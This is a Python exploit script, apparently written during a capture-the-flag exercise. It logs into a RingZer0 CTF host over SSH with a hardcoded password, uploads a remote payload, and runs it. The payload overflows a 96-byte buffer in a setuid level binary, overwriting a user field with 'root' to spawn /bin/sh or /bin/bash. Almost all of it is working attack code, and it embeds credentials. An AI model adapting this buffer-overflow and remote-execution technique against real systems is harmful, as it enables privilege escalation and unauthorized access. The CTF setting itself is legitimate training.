#!/usr/bin/env python3
import os
import sys
import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10080
PW = os.environ.get("LEVEL2_PASSWORD", "TJyK9lJwZrgqc8nIIF6o")

REMOTE = r'''#!/usr/bin/python2
import subprocess, sys
def attempt(cmd, tail):
    prefix = cmd + "\x00"
    payload = prefix + ("A" * (96 - len(prefix))) + "root\x00"
    data = "nobody\nKsdkjkk32avsh\n" + payload + "\n" + tail
    p = subprocess.Popen(["/levels/level2"], stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    out, err = p.communicate(data)
    print("=== %r ===" % cmd)
    print("RC", p.returncode)
    print("OUT", repr(out))
    print("ERR", repr(err))
attempt("/bin/cat", "HELLO_STDIN\n")
attempt("/bin/sh", "id\nprintf SH_OK\\n\n")
attempt("/bin/bash", "id\nprintf BASH_OK\\n\n")
'''

def main():
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(HOST, port=PORT, username="level2", password=PW, timeout=12)
    path = "/tmp/codex_stdin.py"
    cmd = "cat > %s <<'PY'\n%s\nPY\n/usr/bin/python2 %s; rm -f %s" % (path, REMOTE, path, path)
    _, stdout, stderr = c.exec_command(cmd, timeout=20)
    print(stdout.read().decode("latin-1", "replace"), end="")
    err = stderr.read().decode("latin-1", "replace")
    if err:
        print("STDERR:", err)
    c.close()

if __name__ == "__main__":
    sys.exit(main())
